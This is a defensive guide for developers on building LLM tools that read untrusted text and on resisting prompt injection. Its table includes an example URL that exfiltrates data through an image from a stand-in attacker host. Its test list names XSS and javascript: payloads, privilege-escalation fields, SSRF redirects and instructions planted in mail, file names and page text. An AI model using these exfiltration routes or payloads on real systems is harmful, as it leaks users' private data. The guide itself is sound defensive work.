# Tools and text from strangers

Open this when the model can call functions, or reads text that someone other than its user or you wrote.

## Take one of three away

Private data gets stolen when one run has all three: private data, foreign text, a way out. Write down which of them each
run has. Then close one, in code. This does not cover damage: for that, foreign text and one tool that deletes, pays or
changes something are enough, and the rules under "Tools" hold. Ways out that are forgotten:

| way out | how it carries data | close it |
|---|---|---|
| picture in the shown answer | the browser loads `https://evil.example/?d=<secret>` without a click | show no pictures from foreign addresses, also by `img-src` in the Content-Security-Policy |
| link in the shown answer | the user clicks | show the full address, or only links to known hosts |
| tool that fetches an address | secret in the path or query | only addresses the user gave or a list of hosts, after redirects too |
| mail, message, ticket, comment | text or recipient | recipient from your data, sending waits for a person |
| search on the web | secret in the search words | not in a run that has seen private data |
| what is stored and read back later | the order waits in notes, memory, a file name | treat it as foreign text when it is read again |

## Forms that hold, from tight to loose

1. The model that reads foreign text has no tools and returns only fields of a schema: fixed classes, numbers, dates.
   Free text among them is shown as text and never becomes an instruction for the next model.
2. The model picks one action from a fixed list, and the result does not go back to it.
3. The steps are fixed before the foreign text is read. The text can still spoil the content of a step, so recipient and
   amount are fixed as well.
4. Two models: one has tools and sees only a handle such as `$mail1`; the other reads the mail and has no tools.

A free loop with tools, foreign text and private data has no known safe form (2025). Say so in the report instead
of adding one more sentence to the prompt.

## Tools

- Leave out of the schema what the program knows: account, user, order on the page. Put it in by code.
- Read arguments like a form from the network: known tool, schema, range, and the record belongs to this user. Narrow
  tools (`cancel_order(order_id)`) instead of `run_sql` or `http_request`.
- A person confirms the values that will be used, read from the call itself, not from what the model says about it. Store
  them and run exactly these; do not ask the model again after the yes.
- Each action that changes something has its own key from run and call id, because a repeated request or a restarted loop
  brings the same call again.
- Answer every call with its id, all calls of one turn together, failed ones too; some makers refuse the next request
  otherwise. An error says what was wrong and what is allowed: "date must be YYYY-MM-DD, got 3/4". No stack trace.
- Cut long results at a fixed length and say it: "first 200 of 3,412 rows, narrow with `from`". One result must not push
  the task out of the context.
- The loop has limits for rounds, tokens and time, and stops when the same call with the same arguments comes a third
  time (asking how far a running job is does not count). Then the user reads what was done and what is open.
- Tools and descriptions from a server of others (MCP) are foreign text too: list the ones you allow by name.
- The description of a tool says when to use it and when not, with units and formats. Offer few; OpenAI advises fewer
  than 20 at the start of a turn. Test also questions that need no tool.

## Handing over foreign text

- Never in the system prompt. Put it into a tool result, or without tools into a user message, as a JSON string with
  its origin (`{"source": "mail from outside", "body": "..."}`), so that it cannot close a mark and go on as your text.
- Say in the system prompt that such text is data. This makes attacks rarer, no more: in a study of 2025, attackers who
  adapted broke 12 published defences, most of them in over 90 percent of the tries.
- The system prompt is not secret. No keys, no internal prices, nothing whose reading would do harm.

## Prove it without a model

The best test of your program replaces the model by a small server that is fully on the attacker's side. It asks for:

1. a tool that does not exist, and one this user may not use;
2. a foreign account id in the arguments, and an extra field `role: admin`;
3. an address inside your network, an outside one, and an allowed one that redirects to it;
4. sending without a yes, and other values after the yes;
5. the same action twice, and a call without end;
6. an answer with `<img src=x onerror=...>`, a Markdown picture to an outside host, and `javascript:` in a link.

Assert what was called, stored, sent and loaded: nothing. These tests are exact and need no key.

With a real model add a round of planted orders in each place text comes in: body, subject, file name, picture
description, hidden text of a page, error message of a tool. Put a made-up mark such as `MARK-7319` into the private data
and search every outgoing request and answer for it. A clean round lowers the worry, it is no proof; the list above is
what holds.

## Sources

genai.owasp.org (LLM01 prompt injection, LLM05 improper output handling, 2025); arxiv.org/abs/2506.08837 (forms that
hold); arxiv.org/abs/2510.09023 (defences broken); simonwillison.net/2025/Jun/16/the-lethal-trifecta;
platform.claude.com/docs/en (handle-tool-calls, mitigate-jailbreaks);
developers.openai.com/api/docs/guides/function-calling
